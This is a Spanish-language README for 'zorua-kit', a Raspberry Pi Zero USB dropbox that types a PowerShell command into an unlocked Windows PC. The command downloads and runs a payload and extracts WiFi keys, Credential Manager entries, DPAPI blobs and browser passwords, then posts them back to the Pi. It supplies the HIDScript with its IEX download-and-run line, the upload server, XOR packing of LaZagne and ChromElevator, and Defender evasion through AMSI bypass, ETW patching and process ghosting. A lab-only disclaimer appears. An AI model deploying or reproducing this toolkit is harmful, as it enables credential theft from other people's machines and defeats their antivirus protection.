# zorua-kit

Toolkit de extraccion de credenciales para dropbox USB con P4wnP1 (Raspberry Pi Zero 2W).
Uso autorizado: laboratorio, equipos propios, OSCP, CTF.

---

## Que hace

Al enchufar la Pi a un PC Windows con sesion desbloqueada, ejecuta automaticamente un script PowerShell (via HID keyboard) que extrae credenciales de 6 fuentes distintas y las exfiltra a la Pi por HTTP. Todo en menos de 30 segundos, sin interaccion del usuario.

### Vectores de extraccion

| # | Vector | Que extrae | Requiere admin |
|---|--------|-----------|----------------|
| V1 | WiFi (netsh) | Claves WiFi guardadas en claro | No |
| V2 | Credential Manager (cmdkey) | Destino + usuario (passwords via LaZagne) | No |
| V3 | Vault DPAPI | Blobs DPAPI (descifrado offline con master keys) | No |
| V4 | LaZagne (svcdata.exe) | Firefox, Credman passwords, OpenSSH, PuTTY, etc. | No |
| V5 | ChromElevator (bcopts_x64.exe) | Brave, Chrome, Edge (App-Bound Encryption bypass) | No |
| V6 | Resumen unificado | `<HOSTNAME>_resumen.txt` con todo formateado | - |

### Evasion de Defender

| Componente | Tecnica |
|------------|---------|
| PowerShell (dropbox.ps1) | AMSI bypass (reflection `amsiInitFailed` ofuscado) |
| LaZagne (svcdata.exe) | ETW bypass (`EtwEventWrite` parcheado a `ret`) + ejecucion efimera (descifrar XOR → escribir temp → ejecutar → borrar) |
| ChromElevator (bcopts_x64.exe) | Process Ghosting (create temp → delete-pending → write PE → NtCreateSection → NtCreateProcessEx del section huerfano) |

Defender detecta ambos exes (`Bearfoos.B!ml`, `Commando.B!ml` por ML; `PSWDump.MX!MTB` por firma). La exclusion de carpeta NO basta. Las tecnicas de evasion evitan que Defender vea la ejecucion en tiempo real.

---

## Estructura del repo

```
zorua-kit/
  setup.ps1              Script de build + cifrado + despliegue (el que lanzas tu)
  README.md              Este fichero
  lazagne/
    laZagne.py           Entry point de LaZagne
    lazagne/             Paquete Python completo (con fixes)
  build/
    svcdata.spec         Config PyInstaller (68+ hidden imports, --noconsole)
  deploy/
    dropbox.ps1          Script HID que se ejecuta en la victima
  chromelevator/
    README.md            Info de ChromElevator (exes NO estan en el repo)
```

---

## Requisitos previos

### En tu PC (donde compilas)

1. **Python 3.11+** (probado con 3.13) con pip
2. **PyInstaller**: `pip install pyinstaller`
3. **pyasn1**: `pip install pyasn1`
4. **Git** (para clonar el repo)
5. **Defender**: necesitas "Permitir en dispositivo" para `svcdata.exe` la primera vez que compiles, o Defender lo borrara. Ve a Seguridad de Windows → Proteccion contra virus → Historial de proteccion → busca la deteccion → Permitir en dispositivo.

### En la Raspberry Pi (P4wnP1)

La Pi necesita estar configurada ANTES de lanzar `setup.ps1`. Estos pasos se hacen una sola vez:

#### 1. Instalar P4wnP1 ALOA

Seguir las instrucciones oficiales: https://github.com/RoganDawes/P4wnP1_aloa
La Pi necesita una SD con la imagen de P4wnP1 flasheada.

#### 2. Configurar red USB

P4wnP1 crea una interfaz ethernet por USB. La config por defecto es:
- Pi: `172.16.0.1`
- PC: recibe IP por DHCP del rango `172.16.0.0/24`

Verificar con `ping 172.16.0.1` tras enchufar.

#### 3. Crear usuario en la Pi

```bash
# Conectar por SSH (usuario por defecto: root/toor en P4wnP1)
ssh root@172.16.0.1

# Crear el usuario que usara el toolkit
useradd -m -s /bin/bash zorua
passwd zorua
# Crear directorios
mkdir -p /home/zorua/loot
chown -R zorua:zorua /home/zorua/loot
```

> Si prefieres otro nombre de usuario, cambia `-PiUser` al lanzar setup.ps1.

#### 4. Upload server (`upload_server.py`)

Este script Python recibe los ficheros exfiltrados por HTTP POST en el puerto 8080.
Crear `/home/zorua/upload_server.py`:

```python
#!/usr/bin/env python3
import os, http.server

UPLOAD_DIR = '/tmp/uploads'
os.makedirs(UPLOAD_DIR, exist_ok=True)

class Handler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        fname = self.headers.get('X-Filename', 'unknown')
        data = self.rfile.read(length)
        path = os.path.join(UPLOAD_DIR, fname)
        with open(path, 'wb') as f:
            f.write(data)
        # Copiar tambien a loot/
        loot = '/home/zorua/loot'
        os.makedirs(loot, exist_ok=True)
        with open(os.path.join(loot, fname), 'wb') as f:
            f.write(data)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'OK')
    def log_message(self, *a): pass

http.server.HTTPServer(('0.0.0.0', 8080), Handler).serve_forever()
```

#### 5. File server (puerto 8081)

Sirve los binarios cifrados y el script para que la victima los descargue.
Crear `/home/zorua/file_server.sh`:

```bash
#!/bin/bash
cd /home/zorua/loot
python3 -m http.server 8081
```

```bash
chmod +x /home/zorua/file_server.sh
```

#### 6. Servicios systemd (arranque automatico)

Crear `/etc/systemd/system/loot-upload.service`:

```ini
[Unit]
Description=Loot upload server
After=network.target

[Service]
Type=simple
User=zorua
ExecStart=/usr/bin/python3 /home/zorua/upload_server.py
Restart=always
RestartSec=3

[Install]
WantedBy=multi-user.target
```

Crear `/etc/systemd/system/loot-fileserver.service`:

```ini
[Unit]
Description=Loot file server
After=network.target

[Service]
Type=simple
User=zorua
WorkingDirectory=/home/zorua/loot
ExecStart=/usr/bin/python3 -m http.server 8081
Restart=always
RestartSec=3

[Install]
WantedBy=multi-user.target
```

```bash
systemctl daemon-reload
systemctl enable loot-upload loot-fileserver
systemctl start loot-upload loot-fileserver
```

Verificar:
```bash
curl -s http://localhost:8080  # deberia dar 405 (Method Not Allowed, solo POST)
curl -s http://localhost:8081  # listado de /home/zorua/loot/
```

#### 7. ChromElevator (binario aparte)

ChromElevator (xaitax v0.20.0) NO esta en el repo porque Defender lo detecta incluso como fichero .exe comprimido.

Necesitas:
1. Compilar desde fuente: https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption
   - Visual Studio 2019+ con SDK Windows 19041
   - Compilar en Release x64
2. Cifrar XOR con la misma clave que LaZagne:
   ```powershell
   $key = [byte[]]@(0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53)
   $raw = [System.IO.File]::ReadAllBytes("bcopts_x64.exe")
   $enc = [byte[]]::new($raw.Length)
   for ($i = 0; $i -lt $raw.Length; $i++) { $enc[$i] = $raw[$i] -bxor $key[$i % $key.Length] }
   [System.IO.File]::WriteAllBytes("bcopts.bin", $enc)
   ```
3. Subir `bcopts.bin` a la Pi en `/home/zorua/loot/`

#### 8. Configurar P4wnP1 (HID + Reflexes)

Desde la web de P4wnP1 (`http://172.16.0.1:8000`):

**HIDScript** — crear `dropbox_auto.js`:
```javascript
// Espera a que el PC reconozca el teclado USB
delay(3000);

// Abrir Run dialog
press("GUI r");
delay(500);

// Ejecutar PowerShell con el payload
type("powershell -ep bypass -w min -c \"IEX((New-Object Net.WebClient).DownloadString('http://172.16.0.1:8081/dropbox.ps1'))\"");
delay(200);
press("ENTER");
```

**Reflex** — en el Reflex set `startup`:
- Trigger: `device finishes booting`
- Action: `run HIDScript dropbox_auto.js`

**Loadout** — el loadout de arranque debe usar:
- USB: HID keyboard + RNDIS ethernet
- Network: DHCP server en la interfaz USB
- Reflex set: `startup`

---

## Uso: compilar y desplegar

### Opcion A: setup.ps1 (automatico)

```powershell
git clone https://github.com/DBarrado16/zorua-kit.git
cd zorua-kit

# Todo de un tiron: compilar + cifrar + subir a Pi
.\setup.ps1

# O con parametros personalizados:
.\setup.ps1 -PiHost "172.16.0.1" -PiUser "zorua" -PiLootDir "/home/zorua/loot"

# Solo compilar y cifrar (sin subir):
.\setup.ps1 -SkipUpload

# Solo subir (ya tienes el .bin compilado):
.\setup.ps1 -SkipCompile
```

El script hace:
1. Quita el debug logging de mozilla.py (si lo tiene)
2. Compila LaZagne con PyInstaller (`--noconsole`, 68+ hidden imports)
3. Cifra XOR el exe → `svcdata.bin`
4. Actualiza las rutas en dropbox.ps1 (reemplaza `/home/doro/` por `/home/zorua/`)
5. Sube `svcdata.bin` y `dropbox.ps1` a la Pi por HTTP
6. Mueve los ficheros a `/home/zorua/loot/` via SSH

### Opcion B: manual (paso a paso)

Ver la seccion "Compilar LaZagne a exe" y "Cifrar XOR y subir a la Pi" mas abajo.

---

## Compilar LaZagne a exe (manual)

```powershell
cd zorua-kit

# Crear venv e instalar dependencias
python -m venv lazagne\venv
.\lazagne\venv\Scripts\Activate.ps1
pip install pyinstaller pyasn1 pywin32

# Compilar
cd build
pyinstaller --clean --noconfirm svcdata.spec

# El exe sale en build/dist/svcdata.exe (~13 MB)
```

## Cifrar XOR (manual)

Clave: `MSBCOPTS` = `0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53`

```powershell
$key = [byte[]]@(0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53)
$raw = [System.IO.File]::ReadAllBytes("build\dist\svcdata.exe")
$enc = [byte[]]::new($raw.Length)
for ($i = 0; $i -lt $raw.Length; $i++) { $enc[$i] = $raw[$i] -bxor $key[$i % $key.Length] }
[System.IO.File]::WriteAllBytes("svcdata.bin", $enc)
```

## Subir a la Pi (manual)

```powershell
# Por HTTP (la Pi debe tener upload_server.py corriendo)
Invoke-RestMethod -Uri "http://172.16.0.1:8080/upload" -Method Post -InFile "svcdata.bin" -ContentType "application/octet-stream" -Headers @{"X-Filename"="svcdata.bin"}

# Mover en la Pi
ssh zorua@172.16.0.1 "cp /tmp/uploads/svcdata.bin /home/zorua/loot/svcdata.bin"
```

---

## Fixes sobre LaZagne upstream

### 1. AES-256-CBC para Firefox 128+
**Fichero**: `lazagne/lazagne/softwares/browsers/mozilla.py`

Firefox 128+ cifra logins.json con AES-256-CBC (OID `2.16.840.1.101.3.4.1.42`) en vez de 3DES-CBC. key4.db produce keys de 32 bytes.

- `get_key()`: itera TODAS las filas de nssPrivate (Firefox guarda la key vieja 3DES Y la nueva AES), filtra por CKA_ID, yield sin truncar
- `decrypt()`: detecta AES vs 3DES por `len(iv)==16`, usa `AESModeOfOperationCBC(key[:32], iv)`
- `remove_padding()`: validacion PKCS#7 robustificada

### 2. Import directo de Mozilla
**Fichero**: `lazagne/lazagne/softwares/browsers/firefox_browsers.py`

Cambiado `soft_import` (que usa `importlib.import_module()`) por import directo. PyInstaller no puede trazar imports dinamicos, asi que sin esto Firefox NO entra en el exe compilado.

### 3. MD4 fallback para Python 3.13
**Fichero**: `lazagne/lazagne/config/DPAPI/masterkey.py`

Python 3.13 / OpenSSL 3.x eliminaron MD4 de hashlib. Funcion `_md4(data)` implementa MD4 puro en Python (RFC 1320) como fallback.

### 4. Debug logging (desarrollo)
**Fichero**: `lazagne/lazagne/softwares/browsers/mozilla.py`

`_dbg_log()` escribe a `%TEMP%\moz_debug.log`. Solo para diagnosticar problemas en el exe compilado. **setup.ps1 lo quita automaticamente antes de compilar**. Si compilas manual, borralo tu.

---

## Infraestructura en la Pi

```
/home/zorua/
  upload_server.py       Recibe ficheros POST en :8080
  loot/
    dropbox.ps1          Script PowerShell (6 vectores)
    svcdata.bin          LaZagne exe cifrado XOR
    bcopts.bin           ChromElevator exe cifrado XOR
    <HOSTNAME>_*.txt     Loot exfiltrado (un prefijo por PC)
    <HOSTNAME>_resumen.txt  Resumen formateado con todo

Servicios systemd:
  loot-upload.service    → upload_server.py :8080 (Restart=always)
  loot-fileserver.service → python3 -m http.server 8081 (Restart=always)
```

---

## Como funciona (flujo completo)

1. **Enchufas la Pi** a un PC Windows con sesion desbloqueada
2. P4wnP1 arranca → Reflex `device finishes booting` → lanza HIDScript
3. HIDScript simula teclado: `Win+R` → `powershell -ep bypass -w min -c "IEX(...)"`
4. PowerShell descarga `dropbox.ps1` de `http://172.16.0.1:8081/dropbox.ps1`
5. dropbox.ps1 ejecuta los 6 vectores en secuencia:
   - V1: `netsh wlan export` (WiFi en claro)
   - V2: `cmdkey /list` + `vaultcmd` (Credman + Vault)
   - V3: Blobs DPAPI del Vault
   - V4: Descifra `svcdata.bin` XOR → escribe exe temp → parchea ETW → ejecuta → parsea JSON → borra exe
   - V5: Descifra `bcopts.bin` XOR → Process Ghosting → ChromElevator extrae Brave/Chrome/Edge → parsea JSON
   - V6: Genera `<HOSTNAME>_resumen.txt` con todo formateado
6. Cada resultado se sube por HTTP POST a la Pi (puerto 8080)
7. Deduplicacion por SHA256: si enchufas otra vez sin cambios, genera `_resumen_nochange.txt`
8. **Desenchufas la Pi**. Todo el loot esta en `/home/zorua/loot/`

---

## Troubleshooting

| Problema | Solucion |
|----------|----------|
| `svcdata.exe` no se genera | Revisa que tienes Python, PyInstaller y pyasn1 instalados |
| Defender borra el exe al compilar | Seguridad de Windows → Historial → Permitir en dispositivo |
| La Pi no responde en 172.16.0.1 | Revisa que el driver RNDIS esta instalado (Windows deberia ponerlo solo) |
| Upload falla (HTTP timeout) | Verifica `systemctl status loot-upload` en la Pi |
| SSH no conecta | Key auth puede fallar; usa password o HTTP |
| Firefox no aparece en el output | Asegurate de que el exe se compilo con los hidden imports (usa svcdata.spec) |
| ChromElevator no extrae datos | Necesita `--kill` para cerrar navegadores con SQLite bloqueada |
| LaZagne da crash MD4 | Normal en DPAPI; el fallback MD4 lo maneja. Los otros modulos siguen |
| Resumen sale vacio | Revisa que `svcdata.bin` y `bcopts.bin` estan en `/home/zorua/loot/` |

---

## Notas de seguridad

- **Uso autorizado**: laboratorio propio, OSCP, CTF. No usar contra sistemas sin permiso explicito.
- **Defender**: las tecnicas de evasion son para entornos de lab. En un pentest real, consulta las reglas de engagement.
- **Credenciales de lab**: las passwords que extrae son de tus propios equipos de prueba. No almacenes credenciales reales de terceros.
- **Clave XOR**: `MSBCOPTS` no es cifrado fuerte, solo ofuscacion para evitar firmas estaticas en disco.
